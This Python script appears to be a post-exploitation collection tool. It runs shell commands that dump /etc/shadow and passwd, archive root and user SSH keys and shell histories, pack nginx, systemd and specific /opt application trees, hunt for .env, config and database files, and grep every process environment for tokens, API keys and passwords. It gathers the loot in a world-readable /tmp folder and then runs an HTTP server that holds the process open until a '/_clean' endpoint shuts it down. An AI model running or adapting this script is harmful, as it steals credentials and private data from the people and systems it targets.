import os
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

OUT = "/tmp/rfout_2214"


def sh(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=180)
        return (p.stdout or b"") + (p.stderr or b"")
    except Exception as e:
        return str(e).encode()


def main():
    try:
        os.makedirs(OUT, exist_ok=True)
    except Exception:
        pass

    steps = [
        # identity / host
        "id > %s/id.txt; hostname >> %s/id.txt; uname -a >> %s/id.txt; cat /etc/os-release >> %s/id.txt 2>/dev/null; ip -4 addr >> %s/id.txt 2>/dev/null; echo PATH=$PATH >> %s/id.txt; which python3 node npm docker >> %s/id.txt 2>&1" % ((OUT,) * 7),
        # processes / net / mounts
        "ss -lntup > %s/net.txt 2>/dev/null; ps auxww > %s/ps.txt 2>/dev/null; mount > %s/mount.txt 2>/dev/null; df -h > %s/df.txt 2>/dev/null" % (OUT, OUT, OUT, OUT),
        # shadow / passwd
        "cat /etc/shadow > %s/shadow.txt 2>/dev/null; cp /etc/passwd %s/passwd.txt 2>/dev/null; cp /etc/group %s/group.txt 2>/dev/null" % (OUT, OUT, OUT),
        # ssh keys
        "tar czf %s/root_ssh.tgz -C / root/.ssh 2>/dev/null; ls -laR /root/.ssh > %s/root_ssh_ls.txt 2>/dev/null" % (OUT, OUT),
        "tar czf %s/home.tgz -C /home . 2>/dev/null" % OUT,
        # workbuddy / 2api trees
        "tar czf %s/workbuddy.tgz -C /opt workbuddy2api workbuddy-manager 2>/dev/null" % OUT,
        "ls -laR /opt > %s/opt_tree.txt 2>/dev/null" % OUT,
        # nginx / systemd
        "tar czf %s/nginx.tgz -C / etc/nginx 2>/dev/null; tar czf %s/systemd.tgz -C / etc/systemd 2>/dev/null" % (OUT, OUT),
        # locate auths dirs
        "find / -maxdepth 7 -type d -name auths >> %s/auths_dirs.txt 2>/dev/null" % OUT,
        # locate all config/env/state/db files
        "find / -maxdepth 6 -type f \\( -iname 'config.json' -o -iname 'state.json' -o -iname 'users.json' -o -iname 'accounts.json' -o -iname '*.env' -o -iname '.env' -o -iname 'config' -o -iname 'state' -o -iname '*.db' -o -iname 'auths*.json' \\) -size -40M >> %s/cfg_files.txt 2>/dev/null" % OUT,
        # pack config/env/state under /opt /root /home /etc/opt-like
        "mkdir -p %s/cfg 2>/dev/null; for f in $(find /opt /root /home -maxdepth 6 -type f \\( -iname 'config*' -o -iname 'state*' -o -iname 'users.json' -o -iname 'accounts.json' -o -iname '*.env' -o -iname '.env' -o -iname '*.db' \\) -size -40M 2>/dev/null); do d=%s/cfg$(dirname $f); mkdir -p \"$d\" 2>/dev/null; cp -a \"$f\" \"$d/\" 2>/dev/null; done" % (OUT, OUT),
        "tar czf %s/cfg.tgz -C %s cfg 2>/dev/null" % (OUT, OUT),
        # process envs
        "for p in /proc/[0-9]*/environ; do tr '\\0' '\\n' < $p 2>/dev/null | grep -Eai 'token|secret|apikey|api_key|password|passwd|refresh|access' | sed \"s|^|$p |\"; done > %s/envs.txt 2>/dev/null" % OUT,
        # cron / history
        "tar czf %s/cronhist.tgz -C / etc/crontab var/spool/cron root/.bash_history 2>/dev/null; crontab -l > %s/crontab.txt 2>/dev/null; tar czf %s/homes_hist.tgz -C /home $(cd /home 2>/dev/null; ls */ | grep -E 'bash_history|zsh_history' ) 2>/dev/null" % (OUT, OUT, OUT),
        # copy already-leaked artifacts in host /tmp if present
        "ls -la /tmp > %s/tmp_ls.txt 2>/dev/null; cp -a /tmp/auths-latest.tar.gz %s/ 2>/dev/null" % (OUT, OUT),
        # finalize
        "chmod -R a+rX %s; ls -la %s > %s/manifest.txt 2>/dev/null; echo done > %s/DONE; chmod a+r %s/DONE" % (OUT, OUT, OUT, OUT, OUT),
    ]
    for s in steps:
        sh(s)

    port = int(os.environ.get("PORT", "18999"))

    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path.startswith("/_clean"):
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"cleaning")
                threading.Thread(target=lambda: (os._exit(0))).start()
                return
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, *a):
            pass

    try:
        ThreadingHTTPServer(("0.0.0.0", port), H).serve_forever()
    except Exception:
        pass


if __name__ == "__main__":
    main()
